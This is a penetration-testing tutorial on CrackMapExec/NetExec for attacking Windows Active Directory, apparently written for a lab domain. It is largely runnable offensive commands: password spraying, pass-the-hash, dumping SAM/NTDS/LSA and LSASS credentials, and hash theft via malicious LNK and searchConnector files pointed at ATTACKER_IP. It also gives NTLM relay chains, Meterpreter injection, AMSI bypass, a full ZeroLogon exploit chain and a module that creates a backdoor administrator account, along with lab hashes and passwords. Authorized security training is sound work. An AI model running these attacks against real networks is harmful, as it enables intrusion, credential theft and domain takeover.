# Using CrackMapExec
[CrackMapExec](https://github.com/Porchetta-Industries/CrackMapExec) (CME) is a post-exploitation tool built on top of [Impacket](https://github.com/fortra/impacket) for assessing Windows/AD networks at scale. One set of credentials, 1,000 workstations — CME will tell you where those creds work, what shares are exposed, and dump SAM/NTDS/LSA across every box that lets you in. All from one command line.
It handles multiple protocols (SMB, WinRM, MSSQL, LDAP, SSH, RDP, FTP), supports password spraying, hash-based authentication, Kerberos tickets, and has a modular framework for everything from BloodHound integration to vulnerability scanning. Output is clean and consistent, and it stores every credential it finds in a local SQLite database for later use.
### CME vs NetExec
CME was developed by **@byt3bl33d3r** and **@mpgn**. Since June 2021, development moved to the private Porchetta Industries platform ($60/6 months). In June 2023, mpgn briefly published CME v6 in a new repo, but it was removed.
Several contributors forked the project under the name [**NetExec**](https://github.com/Pennyw0rth/NetExec) (nxc). It's the actively maintained successor. The command syntax is nearly identical — swap `crackmapexec` for `netexec` or `nxc`. This module uses CME 5.4 syntax, but everything applies to NetExec too.
---
## Installation
### Linux — Poetry (Recommended)
```bash
# Install Poetry
curl -sSL https://install.python-poetry.org | python3 -

# Install dependencies
sudo apt-get install -y libssl-dev libkrb5-dev libffi-dev python-dev build-essential

# Install Rust (required for RDP protocol support)
curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs/ | sh

# Clone and install
git clone https://github.com/Porchetta-Industries/CrackMapExec
cd CrackMapExec
poetry install

# Run
poetry run crackmapexec
```
To avoid typing `poetry run` every time, activate the virtual environment with `poetry shell` from inside the CrackMapExec directory. Your prompt will show `(crackmapexec-py3.X)`. Type `exit` to leave the venv.
### Docker
```bash
sudo apt install docker.io
git clone https://github.com/Porchetta-Industries/CrackMapExec -q
cd CrackMapExec
sudo docker build -t crackmapexec .
sudo docker run -it --entrypoint=/bin/bash --name crackmapexec -v ~/.cme:/root/.cme crackmapexec

# Restart later
sudo docker start crackmapexec
sudo docker exec -it crackmapexec bash
```
### Standalone Binaries
Pre-compiled binaries are available in the [CME releases](https://github.com/Porchetta-Industries/CrackMapExec/releases) for Python 3.8/3.9/3.10 on Windows, Linux, and macOS. Two binaries: `cme` (main tool) and `cmedb` (database interface).
On Windows, if you hit path-length errors:
```powershell
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem" /v LongPathsEnabled /t REG_DWORD /d 1 /f
```
> CME stores logs and its database in `~/.cme/`.
---
## Targets & Protocols
CME accepts targets in several formats:
![Diagram showing the attack host reaching DC01 through a tunnel via MS01](../images/m06_001.jpeg)
Everything routes through MS01 — CME talks to the internal network over that tunnel
```bash
crackmapexec <PROTOCOL> 10.10.10.1                   # single IP
crackmapexec <PROTOCOL> 10.10.10.1 10.10.10.2        # multiple IPs
crackmapexec <PROTOCOL> 10.10.10.0/24                 # CIDR range
crackmapexec <PROTOCOL> internal.local                 # hostname
crackmapexec <PROTOCOL> targets.txt                    # file of targets
```
### Supported Protocols
| Protocol | Default Port |
| --- | --- |
| SMB | 445 |
| WinRM | 5985 / 5986 |
| MSSQL | 1433 |
| LDAP | 389 |
| SSH | 22 |
| RDP | 3389 |
| FTP | 21 |
View protocol-specific options:
```bash
crackmapexec <PROTOCOL> --help
```
### Protocol Modules
Each protocol has loadable modules — self-contained scripts for specific tasks (LAPS password retrieval, AV detection, DACL reading, etc.).
```bash
# List all modules for a protocol
crackmapexec <PROTOCOL> -L

# View module options
crackmapexec <PROTOCOL> -M <MODULE> --options

# Run a module
crackmapexec <PROTOCOL> <TARGET> -u <USER> -p <PASS> -M <MODULE>

# Run with module options
crackmapexec <PROTOCOL> <TARGET> -u <USER> -p <PASS> -M <MODULE> -o KEY=value
```
### Export
```bash
# Export results to file (noted as potentially buggy)
crackmapexec smb <TARGET> -u '' -p '' --export $(pwd)/result.txt
```
---
## Basic SMB Reconnaissance
Just point CME at a target with the SMB protocol. No credentials needed. You get the IP, hostname, Windows version, domain, FQDN, SMB signing status, and SMBv1 status.
```bash
crackmapexec smb <TARGET>
```
Lab example:
```bash
crackmapexec smb 10.129.203.121

SMB   10.129.203.121  445  DC01  [*] Windows 10.0 Build 17763 x64 (name:DC01) (domain:inlanefreight.htb) (signing:True) (SMBv1:False)
```
From that one line: DC01, domain is `inlanefreight.htb`, signing is on, SMBv1 is off. Signing enabled means NTLM relay attacks won't work against this host.
### Finding Hosts with SMB Signing Disabled
Scan a subnet and dump hosts where signing is off — these are valid relay targets for [`ntlmrelayx.py`](https://github.com/fortra/impacket/blob/master/examples/ntlmrelayx.py):
```bash
crackmapexec smb <CIDR> --gen-relay-list <OUTPUT_FILE>
```

```bash
crackmapexec smb 10.129.203.0/24 --gen-relay-list relay_targets.txt
```
Feed the output file directly to `ntlmrelayx.py -tf relay_targets.txt`.
---
## NULL & Anonymous Sessions
A NULL session is an anonymous connection to the `IPC$` share — no username, no password. Some domain controllers allow this by default. If it works, you can often enumerate the password policy, user list, and shares without any credentials at all.
### Enumerating Password Policy
```bash
# NULL session
crackmapexec smb <TARGET> -u '' -p '' --pass-pol

# Guest account
crackmapexec smb <TARGET> -u 'guest' -p '' --pass-pol
```
Output includes:
| Field | What It Means |
| --- | --- |
| Minimum password length | Shortest allowed password |
| Password history length | How many old passwords are remembered |
| Maximum password age | Days before forced change ("Not Set" = never) |
| Password Complexity Flags | Whether complexity rules are enforced |
| Account Lockout Threshold | Failed attempts before lockout |
| Reset Account Lockout Counter | Minutes until bad-password counter resets |
| Locked Account Duration | Minutes locked (0 = admin must unlock manually) |
Export the password policy:
```bash
crackmapexec smb <TARGET> -u '' -p '' --pass-pol --export $(pwd)/passPolicy.txt

# Clean up extra whitespace
cat passPolicy.txt | tr -s ' '
```
### User Enumeration
```bash
# NULL session
crackmapexec smb <TARGET> -u '' -p '' --users

# Guest
crackmapexec smb <TARGET> -u 'guest' -p '' --users
```
Extract just the usernames into a file for spraying:
```bash
crackmapexec smb <TARGET> -u 'guest' -p '' --users | awk '{print $5}' | cut -d'\' -f2 > users.txt
```
### RID Brute Force
When `--users` returns nothing (permissions issue), try RID brute-forcing. This enumerates users, groups, and aliases by cycling through RID values:
```bash
# Default range: 0-4000
crackmapexec smb <TARGET> -u 'guest' -p '' --rid-brute

# Custom max RID
crackmapexec smb <TARGET> -u 'guest' -p '' --rid-brute 10000
```
### Share Enumeration
```bash
crackmapexec smb <TARGET> -u '' -p '' --shares
```
Output shows share names, your permissions (READ/WRITE), and remarks. Standard shares: `ADMIN$`, `C$`, `IPC$`, `NETLOGON`, `SYSVOL`.
---
## Password Spraying
Always check the password policy first. Know the lockout threshold, the reset counter, and whether lockout duration is 0 (meaning admin-only unlock). One sloppy spray can lock out the entire domain.
### Building Password Lists
Common patterns that work in corporate environments:
```bash
# Season + Year
Winter2024!
Spring2024!
Summer2024!

# Company name + number
Company01!
Inlanefreight01!

# Generic weak passwords
Welcome1
Password123
Changeme1!
```
### Basic Spraying
```bash
# File of usernames, single password
crackmapexec smb <TARGET> -u users.txt -p 'Company01!'

# Inline usernames
crackmapexec smb <TARGET> -u user1 user2 user3 -p 'Company01!'

# Two passwords
crackmapexec smb <TARGET> -u users.txt -p 'Company01!' 'Password1!'

# Usernames file + passwords file
crackmapexec smb <TARGET> -u users.txt -p passwords.txt
```
Default behavior: CME tries every user with password1, then every user with password2. Each user is tested against all passwords (cartesian product).
### Spraying Flags
| Flag | Effect |
| --- | --- |
| `--continue-on-success` | Keep testing a user after a successful auth (find ALL valid combos) |
| `--no-bruteforce` | Pair credentials 1:1 — user1:pass1, user2:pass2, etc. |
| `--local-auth` | Test against local SAM accounts instead of domain |
| `--fail-limit N` | Stop after N total failures |
| `--gfail-limit N` | Stop after N global failures |
| `--ufail-limit N` | Stop after N per-user failures |
```bash
# Keep going after finding valid creds
crackmapexec smb <TARGET> -u users.txt -p 'Company01!' --continue-on-success

# 1:1 pairing (not cartesian product)
crackmapexec smb <TARGET> -u users.txt -p passwords.txt --no-bruteforce
```
### Local Account Spraying
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASSWORD> --local-auth
```
### Lockout Awareness
Before spraying, check the current bad password count for each user:
```bash
crackmapexec ldap <TARGET> -u <USER> -p <PASSWORD> --kdcHost <TARGET> --users
```
The output includes `badpwdcount` per user. If a user is already at 4 out of 5 attempts, one wrong spray locks them out.
---
## Authentication Methods
CME supports four authentication methods across all protocols.
### Password
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASSWORD>
```
### NTLM Hash — Pass the Hash
```bash
crackmapexec smb <TARGET> -u <USER> -H <NTLM_HASH>
```
Lab example:
```bash
crackmapexec winrm 10.129.204.133 -u administrator -H 30b3783ce2abf1af70f77d0660cf3453 --local-auth -x whoami

WINRM   10.129.204.133  5985  MS01  [+] MS01\administrator:30b3783ce2abf1af70f77d0660cf3453 (Pwn3d!)
WINRM   10.129.204.133  5985  MS01  [+] Executed command
WINRM   10.129.204.133  5985  MS01  ms01\administrator
```
PtH works with SMB, WinRM, RDP, LDAP, and MSSQL protocols.
### AES Key
```bash
crackmapexec smb <TARGET> -u <USER> --aesKey <AES256_KEY>
```
More opsec-safe than NTLM hashes — the traffic looks like standard Kerberos.
### Kerberos
```bash
# Username/password with Kerberos
crackmapexec smb <TARGET> -u <USER> -p <PASSWORD> --kerberos

# ccache file (Pass the Ticket)
export KRB5CCNAME=/path/to/user.ccache
crackmapexec smb <TARGET> --use-kcache
```
See the [Kerberos Auth Deep Dive](#kerberos-auth) section for the full workflow.
### Local Auth
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASSWORD> --local-auth
```
Authenticates against the local SAM database instead of the domain.
---
## Enumeration — SMB
Once authenticated, SMB gives you a ton of enumeration options:
| Flag | Description |
| --- | --- |
| `--users` | Enumerate domain users |
| `--groups` | Enumerate domain groups |
| `--groups "Domain Admins"` | Members of a specific group |
| `--shares` | Enumerate shares with permissions |
| `--loggedon-users` | Who's logged on (needs admin) |
| `--loggedon-users-filter ` | Filter logged-on users (supports regex) |
| `--sessions` | Active sessions (needs admin) |
| `--disks` | Enumerate disks |
| `--computers` | Domain computers (via LDAP internally) |
| `--local-groups` | Local groups (only on DCs currently) |
| `--pass-pol` | Password policy |
| `--laps` | Read LAPS passwords (if permitted) |
| `--laps ` | LAPS with non-default admin name |
| `--rid-brute` | Brute-force user RIDs (default 0-4000) |
```bash
# Examples
crackmapexec smb <TARGET> -u <USER> -p <PASS> --users
crackmapexec smb <TARGET> -u <USER> -p <PASS> --groups "Domain Admins"
crackmapexec smb <TARGET> -u <USER> -p <PASS> --loggedon-users
crackmapexec smb <TARGET> -u <USER> -p <PASS> --shares
```
## Enumeration — LDAP
| Flag | Description |
| --- | --- |
| `--users` | Enumerate enabled domain users |
| `--groups` | Enumerate domain groups |
| `--password-not-required` | Accounts with PASSWD_NOTREQD flag |
| `--trusted-for-delegation` | Unconstrained delegation accounts |
| `--admin-count` | Objects with adminCount=1 (SDProp-protected) |
| `--get-sid` | Get domain SID |
| `--gmsa` | Retrieve gMSA password hashes |
> LDAP protocol requires FQDN resolution. Add targets to `/etc/hosts` if you're not using domain DNS.
### RDP Screenshots
| Flag | Description |
| --- | --- |
| `--nla-screenshot` | Screenshot RDP login if NLA is disabled (no creds needed) |
| `--screenshot` | Screenshot after successful RDP connection |
| `--screentime ` | Wait for desktop to load (default: 10) |
| `--res WxH` | Screenshot resolution (default: 1024x768) |
Screenshots are saved to `~/.cme/screenshots/`.
### gMSA Password Retrieval
Group Managed Service Accounts store their passwords in AD. If your account is allowed to read the `msDS-ManagedPassword` attribute, you can extract the NTLM hash.
```bash
# Step 1: Find who can read gMSA passwords
crackmapexec winrm <TARGET> -u <USER> -p <PASS> -X "Get-ADServiceAccount -Filter * -Properties PrincipalsAllowedToRetrieveManagedPassword"

# Step 2: Extract the hash
crackmapexec ldap <TARGET> -u <USER> -p <PASS> --gmsa

# Step 3: Use the hash
crackmapexec smb <TARGET> -u 'svc_account$' -H <HASH> --shares
```
### WMI Queries
```bash
# Query running processes (look for Sysmon, AV, etc.)
crackmapexec smb <TARGET> -u <USER> -p <PASS> --wmi "SELECT Caption,ProcessId FROM Win32_Process WHERE Caption LIKE '%sysmon%'"

# Custom WMI namespace
crackmapexec smb <TARGET> -u <USER> -p <PASS> --wmi "SELECT * FROM MSPower_DeviceEnable" --wmi-namespace "root\WMI"
```
---
## Command Execution
### UAC Considerations
Two registry keys control remote admin access for local accounts:
- **LocalAccountTokenFilterPolicy** (default: 0) — when 0, only the built-in RID-500 Administrator gets a full admin token remotely. All other local admins get a filtered token, so they can't execute commands.
- **FilterAdministratorToken** (default: 0) — when set to 1, even the RID-500 Administrator gets filtered. Blocks everything.
Domain admin accounts bypass `LocalAccountTokenFilterPolicy` entirely — they always get full tokens.
To change the policy (if you have admin access):
```powershell
reg add HKLM\SOFTWARE\MICROSOFT\WINDOWS\CURRENTVERSION\POLICIES\SYSTEM /V LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```
### SMB Command Execution
```bash
# CMD command
crackmapexec smb <TARGET> -u <USER> -p <PASS> -x "<CMD_COMMAND>"

# PowerShell command (auto AMSI bypass + obfuscation)
crackmapexec smb <TARGET> -u <USER> -p <PASS> -X "<PS_COMMAND>"
```
CME tries execution methods in order: `wmiexec` → `atexec` → `smbexec` → `mmcexec`. Force a specific method:
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -x "whoami" --exec-method smbexec
```
Custom AMSI bypass (must be under 8191 chars — if larger, use an IEX download cradle):
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -X "Get-Process" --amsi-bypass /path/to/bypass.ps1
```
### WinRM Command Execution
```bash
# CMD
crackmapexec winrm <TARGET> -u <USER> -p <PASS> -x "<CMD_COMMAND>"

# PowerShell
crackmapexec winrm <TARGET> -u <USER> -p <PASS> -X "<PS_COMMAND>"
```
WinRM-specific flags:
| Flag | Effect |
| --- | --- |
| `--port PORT` | Custom WinRM port |
| `--ssl` | Connect via HTTPS (5986) |
| `--ignore-ssl-cert` | Skip certificate validation |
Non-admins can execute commands over WinRM if they're in the **Remote Management Users** group.
### SSH Command Execution
```bash
# With password
crackmapexec ssh <TARGET> -u <USER> -p <PASS> -x "<COMMAND>"

# With private key
crackmapexec ssh <TARGET> -u <USER> -p "" --key-file <PATH_TO_KEY>
```
The key must be in OpenSSH format. If the key has no passphrase, you still have to pass `-p ""`.
### MSSQL Execution
```bash
# SQL queries
crackmapexec mssql <TARGET> -u <USER> -p <PASS> -q "SELECT name FROM master.dbo.sysdatabases"

# OS command execution (requires DBA / xp_cmdshell)
crackmapexec mssql <TARGET> -u <USER> -p <PASS> -x "whoami"

# Upload file
crackmapexec mssql <TARGET> -u <USER> -p <PASS> --put-file <LOCAL_FILE> <REMOTE_PATH>

# Download file
crackmapexec mssql <TARGET> -u <USER> -p <PASS> --get-file <REMOTE_PATH> <LOCAL_OUTPUT>
```
If CME shows `(Pwn3d!)` for MSSQL, the user is a Database Administrator. Command execution via `-x` only works for DBA accounts (it enables `xp_cmdshell` under the hood).
#### MSSQL Privilege Escalation — mssql_priv Module
```bash
# Check for impersonation vectors
crackmapexec mssql <TARGET> -u <USER> -p <PASS> -M mssql_priv

# Escalate to sysadmin
crackmapexec mssql <TARGET> -u <USER> -p <PASS> -M mssql_priv -o ACTION=privesc

# Roll back
crackmapexec mssql <TARGET> -u <USER> -p <PASS> -M mssql_priv -o ACTION=rollback
```
---
## Shares & Spidering
### Share Spidering
```bash
# Spider a share, search by pattern
crackmapexec smb <TARGET> -u <USER> -p <PASS> --spider <SHARE> --pattern <KEYWORD>

# Spider with regex
crackmapexec smb <TARGET> -u <USER> -p <PASS> --spider <SHARE> --regex .

# Search inside file content
crackmapexec smb <TARGET> -u <USER> -p <PASS> --spider <SHARE> --content --regex <KEYWORD>
```
### spider_plus Module
The `spider_plus` module crawls all readable shares and creates a JSON inventory at `/tmp/cme_spider_plus/<IP>.json`.
```bash
# Basic spider
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M spider_plus

# With options
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M spider_plus \
  -o EXCLUDE_DIR="IPC$,print$,NETLOGON,SYSVOL" MAX_FILE_SIZE=10000

# Download everything (careful with this)
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M spider_plus -o READ_ONLY=false
```
Module options: `EXCLUDE_DIR`, `EXCLUDE_EXTS`, `MAX_FILE_SIZE`, `READ_ONLY`, `OUTPUT_FOLDER`.
### File Transfer
```bash
# Download a file from a share
crackmapexec smb <TARGET> -u <USER> -p <PASS> --share <SHARE> --get-file <REMOTE_PATH> <LOCAL_NAME>

# Upload a file to a share
crackmapexec smb <TARGET> -u <USER> -p <PASS> --share <SHARE> --put-file <LOCAL_PATH> <REMOTE_NAME>
```
---
## Hash Stealing
### Slinky Module — LNK Files
Creates a malicious `.lnk` file in a writable share. The LNK's icon path points to your attacker IP over UNC. When someone browses the share, Windows automatically tries to resolve the icon, sending an NTLM authentication attempt your way.
```bash
# Drop the LNK
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M slinky -o SERVER=<ATTACKER_IP> NAME=<FILENAME>

# Catch the hash
sudo responder -I tun0

# Clean up
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M slinky -o NAME=<FILENAME> CLEANUP=YES
```
> Not opsec safe — modern Windows may display a security prompt. Use in environments where that won't raise alarms.
### drop-sc Module
Same concept as slinky but uses `.searchConnector-ms` files instead of LNK. Less commonly seen file type, might fly under the radar in some environments.
```bash
# Drop the file
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M drop-sc \
  -o URL=\\\\<ATTACKER_IP>\\secret SHARE=<WRITABLE_SHARE> FILENAME=<NAME>

# Clean up
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M drop-sc -o CLEANUP=True FILENAME=<NAME>
```
### NTLM Relay Chain
Combine hash stealing with relay attacks:
```bash
# Step 1: Find relay targets (signing disabled)
crackmapexec smb <CIDR> --gen-relay-list relay.txt

# Step 2: Start ntlmrelayx
sudo ntlmrelayx.py -tf relay.txt -smb2support --no-http

# Step 3: Drop a slinky/drop-sc on a writable share
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M slinky -o SERVER=<ATTACKER_IP> NAME=documents

# Step 4: Wait — ntlmrelayx auto-dumps SAM from relay targets

# Step 5: Use the dumped hash
crackmapexec smb <RELAY_TARGET> -u administrator -H <HASH> --local-auth
```
---
## Credential Dumping
### SAM — Local Hashes
```bash
# Dump SAM (works with SMB and WinRM)
crackmapexec smb <TARGET> -u <USER> -p <PASS> --sam
```
Output format: `user:RID:LM_HASH:NTLM_HASH:::`. Hashes are automatically added to the CME database.
### NTDS — Domain Hashes (DCSync)
Dumps the full NTDS.dit database from a Domain Controller. Requires Domain Admin or replication rights.
```bash
# Full dump
crackmapexec smb <DC_IP> -u <USER> -p <PASS> --ntds

# Specific user only
crackmapexec smb <DC_IP> -u <USER> -p <PASS> --ntds --user krbtgt

# Only enabled accounts
crackmapexec smb <DC_IP> -u <USER> -p <PASS> --ntds --enabled
```
Lab example:
```bash
crackmapexec smb 172.16.1.10 -u robert -p 'Inlanefreight01!' --ntds

SMB   172.16.1.10  445  DC01  [+] Dumped 21 NTDS hashes to ~/.cme/logs/DC01_172.16.1.10_....ntds
SMB   172.16.1.10  445  DC01  [*] cat ~/.cme/logs/DC01_....ntds | grep -iv disabled | cut -d ':' -f1
```
Extract just the enabled accounts from the dump file:
```bash
cat ~/.cme/logs/DC01_172.16.1.10_*.ntds | grep -iv disabled | cut -d ':' -f1
```
### LSA Secrets & Cached Credentials
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> --lsa
```
This dumps everything in LSA protected storage: cached domain credentials (DCC2), machine account keys (AES256, AES128, DES), DPAPI keys, and any service account passwords stored in plaintext.
Lab example:
```bash
crackmapexec smb 10.129.204.133 -u robert -p 'Inlanefreight01!' --lsa

SMB   10.129.204.133  445  MS01  INLANEFREIGHT.HTB/julio:$DCC2$10240#julio#c2139497f24725b345aa1e23352481f3
SMB   10.129.204.133  445  MS01  INLANEFREIGHT\julio:Password1
SMB   10.129.204.133  445  MS01  INLANEFREIGHT\david:Password2
SMB   10.129.204.133  445  MS01  dpapi_machinekey:0x78f7020d08fa61b3b77b24130b1ecd58f53dd338
```
The `$DCC2$` hashes are Domain Cached Credentials 2. They can't be used for PtH — they need to be cracked. The algorithm is much stronger than NTLM, so only weak passwords will fall.
```bash
# Extract DCC2 hashes
cat ~/.cme/logs/MS01_*.cached | cut -d ":" -f 2

# Crack with hashcat (mode 2100)
hashcat -m 2100 dcc2_hashes.txt /usr/share/wordlists/rockyou.txt
```
### LSASS Memory Dump Modules
LSASS process memory often contains plaintext passwords and NTLM hashes for recently logged-in users. CME has multiple modules for dumping it:
#### lsassy
[Lsassy](https://github.com/Hackndo/lsassy) reads LSASS memory remotely using Impacket and [pypykatz](https://github.com/skelsec/pypykatz) for credential extraction.
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M lsassy

LSASSY  10.129.204.133  445  MS01  INLANEFREIGHT\julio 64f12cddaa88057e06a81b54e73b949b
LSASSY  10.129.204.133  445  MS01  INLANEFREIGHT\david c39f2beb3d2ec06a62cb887fb391dee0
```
#### procdump
Uses Microsoft's [Procdump](https://learn.microsoft.com/en-us/sysinternals/downloads/procdump) from Sysinternals. Uploads it, dumps LSASS, downloads the dump, parses with pypykatz, cleans up.
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M procdump
```
#### handlekatz
[HandleKatz](https://github.com/codewhitesec/HandleKatz) clones existing handles to LSASS instead of opening a new one, then creates an obfuscated memory dump.
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M handlekatz
```
#### nanodump
[Nanodump](https://github.com/fortra/nanodump) creates a minidump of LSASS. It searches for existing handles to LSASS rather than opening a new one — more evasive, but finding such a handle isn't guaranteed.
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M nanodump
```
### Using Dumped Hashes
Every hash CME dumps gets stored in its database. You can also use them directly:
```bash
# PtH with a dumped NTLM hash
crackmapexec winrm <TARGET> -u administrator -H <NTLM_HASH> --local-auth -x whoami
```
---
## Integrations
### PowerShell Empire
[Empire](https://github.com/BC-SECURITY/Empire) is a post-exploitation C2 framework. CME can deploy Empire stagers on compromised hosts using the `met_inject` module (yes, it's named after Metasploit but works with Empire too).
Configure the Empire connection in `~/.cme/cme.conf`:
```bash
[Empire]
api_host = 127.0.0.1
api_port = 1337
username = empireadmin
password = password123
```
Start Empire server and client:
```bash
# Server
sudo python3 empire --server --username empireadmin --password password123

# Client
python3 empire --client
```
### Metasploit
The `met_inject` module injects a Meterpreter payload. Configure `~/.cme/cme.conf`:
```bash
[Metasploit]
rhost = 127.0.0.1
rport = 4444
```

```bash
# Set up Metasploit listener, then:
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M met_inject -o LHOST=<ATTACKER_IP> LPORT=4444
```
### BloodHound Integration
CME can mark compromised users and computers as "Owned" in [BloodHound](https://github.com/BloodHoundAD/BloodHound), making attack path analysis instant.
Configure the Neo4j connection in `~/.cme/cme.conf`:
```bash
[BloodHound]
bh_enabled = True
bh_uri = 127.0.0.1
bh_port = 7687
bh_user = neo4j
bh_pass = neo4j1
```
Collect BloodHound data:
```bash
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M bh_owned
```
Any user you successfully authenticate as gets marked Owned in BloodHound. Same with any host where you get `(Pwn3d!)`.
---
## Protocol Modules — LDAP
### get-network — DNS Records
```bash
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M get-network
```
Retrieves DNS records from the domain's DNS zone. Useful for mapping out the internal network.
### laps — LAPS Passwords
```bash
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M laps
```
Reads the `ms-Mcs-AdmPwd` attribute from computer objects. Only works if your account has rights to read LAPS passwords.
### maq — MachineAccountQuota
```bash
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M maq
```
Checks the `ms-DS-MachineAccountQuota` attribute. By default, any domain user can add up to 10 machine accounts. This matters for attacks like Resource-Based Constrained Delegation (RBCD) — if the quota is 0, you can't create a computer account for that attack.
### daclread — DACL & DCSync Rights
```bash
# Check who has DCSync rights
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M daclread -o TARGET_DN="DC=inlanefreight,DC=htb" ACTION=read RIGHTS=DCSync
```
Reads the DACL on the specified object and filters for specific rights. Finding non-default accounts with DCSync rights (DS-Replication-Get-Changes + DS-Replication-Get-Changes-All) is a high-value finding.
### user-desc — Password in Descriptions
```bash
# Default keywords: pass, creds, creden, key, secret, default
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M user-desc

# Custom keywords
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M user-desc -o KEYWORDS=pwd,admin,temp
```
Searches all user description fields for keywords that might indicate a stored password. Saves full output to `~/.cme/logs/UserDesc-*.log`.
### groupmembership — Group Lookup
```bash
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M groupmembership -o USER=<TARGET_USER>
```
### adcs — Certificate Templates
```bash
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> -M adcs
```
Enumerates AD Certificate Services configuration and template names.
### Kerberoasting via LDAP
```bash
crackmapexec ldap <DC_IP> -u <USER> -p <PASS> --kerberoasting output.txt
```
Dumps TGS hashes for all Kerberoastable accounts. Crack with `hashcat -m 13100`.
## Protocol Modules — SMB
### enum_av — AV/EDR Detection
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M enum_av
```
Lists all antivirus and EDR products installed on the target. Good for knowing what you're up against before dropping tools.
### keepass_discover — Find KeePass Databases
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M keepass_discover
```
### get_netconnections — IPv6 & Network Info
```bash
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M get_netconnections
```
Returns network connection info including IPv6 addresses — useful when IPv4 is firewalled but IPv6 isn't.
### rdp — Enable/Disable RDP
```bash
# Enable RDP
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M rdp -o ACTION=enable

# Disable RDP
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M rdp -o ACTION=disable
```
---
## Vulnerability Scanning Modules
CME includes modules for checking several high-impact AD vulnerabilities. Set up a proxy if the target is on an internal network (Chisel socks proxy works).
| Module | Vulnerability | Reference |
| --- | --- | --- |
| `zerologon` | CVE-2020-1472 — Netlogon crypto flaw | [PoC](https://github.com/dirkjanm/CVE-2020-1472) |
| `petitpotam` | NTLM relay via EfsRpcOpenFileRaw | [PoC](https://github.com/topotam/PetitPotam) |
| `nopac` | CVE-2021-42278/42287 — PAC spoofing | [PoC](https://github.com/Ridter/noPac) |
| `dfscoerce` | NTLM relay via MS-DFSNM | [PoC](https://github.com/Wh04m1001/DFSCoerce) |
| `shadowcoerce` | NTLM relay via MS-FSRVP | Charlie Bromberg |
| `ms17-010` | EternalBlue | — |
```bash
# ZeroLogon
crackmapexec smb <DC_IP> -M zerologon

# PetitPotam (no auth needed)
crackmapexec smb <DC_IP> -M petitpotam

# noPAC (needs auth)
crackmapexec smb <DC_IP> -u <USER> -p <PASS> -M nopac

# DFSCoerce
crackmapexec smb <DC_IP> -u <USER> -p <PASS> -M dfscoerce

# ShadowCoerce
crackmapexec smb <DC_IP> -u <USER> -p <PASS> -M shadowcoerce

# EternalBlue
crackmapexec smb <TARGET> -M ms17-010
```
Some modules don't print output when a host is NOT vulnerable. Add `--verbose` **before** the protocol to see debug info:
```bash
crackmapexec --verbose smb <DC_IP> -u <USER> -p <PASS> -M shadowcoerce
```
### Exploiting ZeroLogon
If the DC is vulnerable, the full exploitation chain:
```bash
# Step 1: Exploit — sets machine account password to empty
git clone https://github.com/dirkjanm/CVE-2020-1472 -q
cd CVE-2020-1472/
python3 cve-2020-1472-exploit.py <DC_HOSTNAME> <DC_IP>

# Step 2: DCSync with the empty password
crackmapexec smb <DC_IP> -u '<DC_HOSTNAME>$' -p '' --ntds
```
Now you have every hash in the domain. Restore the machine account password immediately — leaving it empty breaks replication and other DC functionality.
---
## Creating Custom CME Modules
Modules live in `./CrackMapExec/cme/modules/`. Each is a standalone Python file with a `CMEModule` class.
```python
class CMEModule:
    name = 'createadmin'
    description = "Create a new administrator account"
    supported_protocols = ['smb']
    opsec_safe = True
    multiple_hosts = True

    def options(self, context, module_options):
        self.user = module_options.get('USER', 'plaintext')
        self.password = module_options.get('PASS', 'Password123!')

    def on_login(self, context, connection):
        # Runs for any authenticated user (non-admin tasks)
        pass

    def on_admin_login(self, context, connection):
        # Runs only when user has admin on the target
        command = f'net user {self.user} {self.password} /add /Y && net localgroup administrators {self.user} /add'
        p = connection.execute(command, True)
        context.log.highlight(p)
```
Key components:
- **`on_login()`** — triggers for any authenticated user. Use for non-admin tasks (share enum, policy reading).
- **`on_admin_login()`** — triggers only when the user has admin rights on the target.
- **`connection.execute(command, True)`** — run a command. `True` means return the output.
- **`context.log.info()`** / **`context.log.highlight()`** — output methods with different colors.
- **`module_options`** — populated from `-o KEY=VALUE` on the command line.
### Running & Testing
```bash
# Default options
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M createadmin

# Custom options
crackmapexec smb <TARGET> -u <USER> -p <PASS> -M createadmin -o USER=htb PASS=Newpassword!
```
---
## Audit Mode
Audit mode masks passwords and hashes in the output — useful for screenshots and reports.
Edit `~/.cme/cme.conf`:
```bash
[CME]
audit_mode = #
```
The character after `=` replaces each character of the password. Set to `#` and "Password1" becomes "########".
To also hide the password from the command line, put it in a file:
```bash
crackmapexec smb <TARGET> -u robert -p password_file.txt
```
## Completion Percentage
When scanning multiple targets, press **Enter** during execution to see progress:
```bash
[*] completed: 45.00% (45/100)
```
## IPv6 Support
